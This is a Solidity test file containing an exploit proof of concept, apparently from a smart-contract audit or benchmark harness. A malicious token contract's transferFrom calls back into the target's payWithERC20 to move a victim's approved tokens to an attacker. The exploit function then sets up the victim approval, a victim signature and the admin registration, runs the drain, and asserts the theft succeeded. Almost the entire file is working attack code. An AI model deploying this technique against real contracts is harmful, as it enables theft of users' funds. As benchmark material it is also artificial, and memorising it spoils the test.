// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

interface IBlueprintPay_225_L05_r1 {
    function payWithERC20(address erc20TokenAddress, uint256 amount, address fromAddress, address toAddress) external;
}

contract MaliciousToken_225_L05_r1 {
    IBlueprintPay_225_L05_r1 public blueprint;
    address public mockToken;
    address public victim;
    address public attacker;
    uint256 public stealAmount;

    constructor(address _blueprint, address _mockToken, address _victim, address _attacker, uint256 _amount) {
        blueprint = IBlueprintPay_225_L05_r1(_blueprint);
        mockToken = _mockToken;
        victim = _victim;
        attacker = _attacker;
        stealAmount = _amount;
    }

    function transferFrom(address, address, uint256) external returns (bool) {
        blueprint.payWithERC20(mockToken, stealAmount, victim, attacker);
        return true;
    }
}

contract Exploit_225_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = vm.addr(0xB0B);
        uint256 victimFunds = 1000e18;
        uint256 stealAmount = 500e18;

        MaliciousToken_225_L05_r1 mal = new MaliciousToken_225_L05_r1(address(blueprint), address(mockToken), victim, attacker, stealAmount);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.addPaymentAddress(address(mal));
        blueprint.setCreateAgentTokenCost(address(mal), 1);

        mockToken.mint(victim, victimFunds);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";
        (bytes memory sig, address signer) = generateSignature(projectId, base64Proposal, serverURL);
        require(signer == victim, "signer mismatch");

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(projectId, base64Proposal, address(0), serverURL, address(mal), sig);

        assertEq(mockToken.balanceOf(attacker), stealAmount, "attacker did not steal");
        assertEq(mockToken.balanceOf(victim), victimFunds - stealAmount, "victim not drained");
    }
}
